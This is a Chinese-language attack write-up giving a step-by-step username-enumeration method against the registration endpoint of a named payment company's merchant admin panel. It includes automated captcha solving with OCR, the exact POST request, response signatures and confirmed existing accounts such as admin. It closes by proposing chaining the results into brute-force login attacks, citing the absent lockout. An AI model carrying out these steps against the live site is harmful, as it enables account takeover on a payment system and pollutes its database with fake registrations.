# KoiPayment 商户后台注册接口账号枚举 oracle（admin.koipayment.net:2096 /WebService/Register.ashx）

## 原理
注册接口在图形验证码通过后做用户名唯一性校验，对「用户名已存在」与「用户名可用」返回完全不同的 JSON 文案，
构成稳定的账号存在性 oracle（CWE-204 可观察响应差异 / CWE-200 信息泄露）。
已注册名 → {"result":"注册失败！"}；可用名 → {"result":"注册成功,请等待管理员审核！"}。
手机号/邮箱/长度均不影响判定（对照实验已证），差分唯一变量是用户名存在性。

## 前置条件
- 目标可达：https://admin.koipayment.net:2096（Cloudflare 后的管理后台源站）
- 无需任何账号/登录
- 依赖：python3 + requests + ddddocr（pip install requests ddddocr）

## 复现步骤
### 1) 取验证码并 OCR
GET https://admin.koipayment.net:2096/CodeImage.aspx
→ 200，PNG 70x22 白字彩底 4 位验证码；ddddocr classification 识别为 4 位字符，POST 时填 SndCode 字段。
OCR 命中率约 30%，识别失败就丢弃重取。会话 cookie 非必需（GET /register 取 cookie 亦可，不绑定验证码）。

### 2) 判别请求（每个候选用户名一发，配全新手机号/邮箱消除变量）
POST https://admin.koipayment.net:2096/WebService/Register.ashx
Content-Type: application/x-www-form-urlencoded

MobilePhone=<全新随机手机号>&LoginName=<候选用户名>&LoginPassword=Test@12345&ReLoginPassword=Test@12345&MerchantName=shop<候选名>&Email=<全新随机邮箱>&ContactQQ=334455&SndCode=<OCR码>

### 3) 判据（HTTP 恒为 200，看 body JSON）
- {"result":"注册失败！","msg":"注册失败！","url":"/index.aspx"}  → 用户名已存在（命中）
- {"result":"注册成功,请等待管理员审核！","msg":"注册成功,请等待管理员审核！","url":"/index.aspx"} → 用户名不存在

## 已实测样本
- 存在：admin / merchant / agent / test / koitest2231a → 全部「注册失败！」
- 不存在（阴性对照）：zq1x(4位) / krgax(5位) / x99hbr(6位) / udl1143v(8位) → 全部「注册成功」
- 变量控制：用全新手机号 + 全新邮箱重测 admin / merchant / agent / test 仍全部「注册失败」
  → 证明「注册失败」不是手机号/邮箱/长度/验证码导致，唯一变量是用户名存在性。

## 失败时的常见原因
- 判不出差分或返回其他错误 → OCR 识别错了（命中率约 30%），重取 CodeImage.aspx 重新识别再 POST。
- SndCode 校验失败 → 用同一个 requests.Session：先 GET /register，再 GET CodeImage.aspx，立刻 OCR 并 POST。
- 方向搞反 → 「注册成功」= 名字可用 = 不存在；「注册失败」= 已存在。
- 副作用提醒：空闲名会**真实注册入库**（待审核状态），批量枚举时对未命中名记账，避免重复写库污染目标。

## 串联价值
同站 /login 侧已实测：验证码可 OCR 自动化 + 无失败锁定/限速（百余次登录尝试未封禁）。
因此本枚举的命中名单（尤其 admin 等特权名）可直接支撑定向口令攻击，形成「枚举 → 定向爆破」链。